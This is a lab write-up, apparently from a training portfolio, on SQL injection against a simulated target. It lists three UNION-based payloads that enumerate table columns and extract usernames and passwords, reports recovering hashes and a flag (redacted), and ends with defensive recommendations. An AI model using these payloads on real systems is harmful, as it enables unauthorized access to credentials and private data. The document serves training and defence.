# Lab 04 — SQL Injection: From Error to Data
Status: 10/10 confirmed. Authorized simulated target: http://10.10.10.5/product.php?id=1.

## Methodology
Trigger a database error, determine column count, reflect UNION output, enumerate database metadata and retrieve lab records. The original query had three columns. UNION requires matching column counts and compatible types. A quote can terminate a vulnerable string and a SQL comment can suppress trailing query text.

Confirmed simulator commands:
```text
sqli 1' UNION SELECT 1, column_name, 3 FROM information_schema.columns WHERE table_name='users'-- -
sqli 1' UNION SELECT 1, username, password FROM users-- -
sqli 1' UNION SELECT 1, username, password FROM notes-- -
```
The first command returned a three-column reflection confirmation rather than actual column names. The second returned three account records. The third returned the flag; the simulator simplifies schema handling, so this does not establish the real notes column names.

## Questions and findings
Database engine: MySQL. Column count: 3. Credential table: users. Admin password hash recovered, along with jsmith and finance records. Notes flag recovered. Hashes and flag redacted for public portfolio hygiene.

## SOC analysis
Unsafe query construction can expose data without administrator authentication. Use parameterized queries, least-privilege database accounts, safe error handling and monitoring of anomalous query patterns. Store passwords using salted adaptive password hashing.
